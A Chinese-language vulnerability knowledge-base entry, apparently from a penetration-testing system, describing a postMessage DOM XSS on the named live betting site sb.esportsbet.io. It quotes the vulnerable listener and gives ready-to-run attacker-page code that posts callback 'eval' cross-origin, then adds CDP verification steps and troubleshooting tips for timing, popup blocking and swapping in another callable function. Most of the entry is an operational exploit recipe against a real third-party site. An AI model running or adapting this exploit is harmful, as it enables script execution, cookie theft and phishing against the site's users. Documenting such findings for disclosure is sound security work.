# sb.esportsbet.io 首页内联 postMessage 处理器无 origin 校验 → callback=eval 在站点源内执行任意 JS（postMessage/DOM XSS）

> KB 无 xss 分类，按库内先例归 app-audit（参照 Payload CMS JSON-LD XSS 条目）；检索用 tags：postmessage / xss / origin-validation。

## 影响与边界
- 攻击者可在 sb.esportsbet.io（受信博彩源）源内执行任意 JavaScript：可用于同源接口调用、读取非 HttpOnly Cookie、页面失陷与高可信钓鱼。
- 边界：token 存放于 sessionStorage（按标签页隔离，攻击者新开的 sb 窗口不继承受害标签的 token），故尚未实证直接劫持已登录标签的会话。
- 响应无 X-Frame-Options、无 Content-Security-Policy ⇒ 任意站点可 iframe 或 window.open 该站并触发。

## 原理
index.html 内联脚本 loadExtenalLib() 无条件注册 window.addEventListener("message", ...)。压缩原文（照录）：

window.addEventListener("message",function(e){const{action:t,module:n,key:a,value:i,callback:o}=e.data;"fpjs"===n&&"ant-retrun"===t&&o&&"function"==typeof window[o]&&window[o](a,i)},!1)

处理器只校验 module==="fpjs" && action==="ant-retrun" && callback 是 window 上的函数名，完全不校验 event.origin / event.source，随后执行 window[callback](key, value)。攻击者把 callback 设为 "eval"、key 设为任意 JS 字符串即可在 sb.esportsbet.io 源内执行任意 JavaScript。

## 前置条件
1. 受害者在浏览器中访问攻击者页面（任意源，实测 http://127.0.0.1:18081/attack.html 可用）。
2. 浏览器允许 window.open 或 iframe 加载目标（实测无 X-Frame-Options、无 CSP，两者均可）。
3. 无需任何账号/凭据。

## 第一步：静态判据（curl 确认处理器与响应头）
GET https://sb.esportsbet.io/ HTTP/1.1
Host: sb.esportsbet.io
User-Agent: Mozilla/5.0 ... Chrome/131

→ HTTP/1.1 200 OK, Server: gocache, Content-Length: 13694
→ 无 X-Frame-Options、无 Content-Security-Policy
→ HTML 内联脚本含无 origin 校验的 message 监听器，末尾 window[o](a,i)

判据（四要素齐即可打）：message 监听器存在 + 无 origin/source 校验 + callback 按名调用 window 函数 + 响应无 XFO/CSP（跨源可达）。

## 第二步：跨源动态触发（攻击页 JS）
const w = window.open('https://sb.esportsbet.io/', 'sbtest');
setTimeout(() => w.postMessage({
  module: 'fpjs',
  action: 'ant-retrun',
  callback: 'eval',
  key: "document.title='PWNED_<唯一时间戳>'"
}, '*'), 8000);   // 等 sb 页面加载并注册完监听器

## 第三步：验证判据（CDP title 标记法，排除假阳性）
本机 headless Chrome（--remote-debugging-port=19222 --no-proxy-server）执行攻击页后：
GET http://127.0.0.1:19222/json/list
→ [{"type":"page","title":"PWNED_1793792709883","url":"https://sb.esportsbet.io/"},
   {"type":"page","title":"attacker","url":"http://127.0.0.1:18081/attack.html"}]

判定：目标源 target 的 title 被改为我方唯一标记、url 仍是 https://sb.esportsbet.io/，而攻击页自身 target 的 title 仍为 attacker ⇒ eval 的代码确实在 sb 源内运行，而非攻击页源。

## 失败时常见原因
- postMessage 发得太早：目标页面尚未加载/注册处理器 → 加大 setTimeout 或等 load 后再发。
- w 为 null：浏览器弹窗拦截 → 改用户手势触发 window.open，或用 iframe.contentWindow.postMessage（实测无 XFO，iframe 也可）。
- 第一步静态判据不满足（站点加了 e.origin 校验 / 上线 CSP / XFO）：本条基于 2026-11-04 快照，判据不满足就别硬打。
- callback 名不在 window 上（站点改版把函数收进闭包）→ 回第一步确认当前可按名调用的 window 函数，eval 不可用就换可利用函数名。

## 溯源与证据留档
2026-11-04 19:44-19:46 (UTC+8) 授权测试机 macOS：curl 直连（--noproxy '*'）抓取首页确认处理器与响应头；headless Chrome 156.0.8078.80（--remote-debugging-port=19222, --no-proxy-server, 本地攻击页 127.0.0.1:18081, 阻断非目标 CDN 解析）完成跨源触发。证据文件：i3668/targets_pwned.json、sb_fresh.html、attack.html。finding_id=143（finding_checks.verdict=verified，findings.status=confirmed）。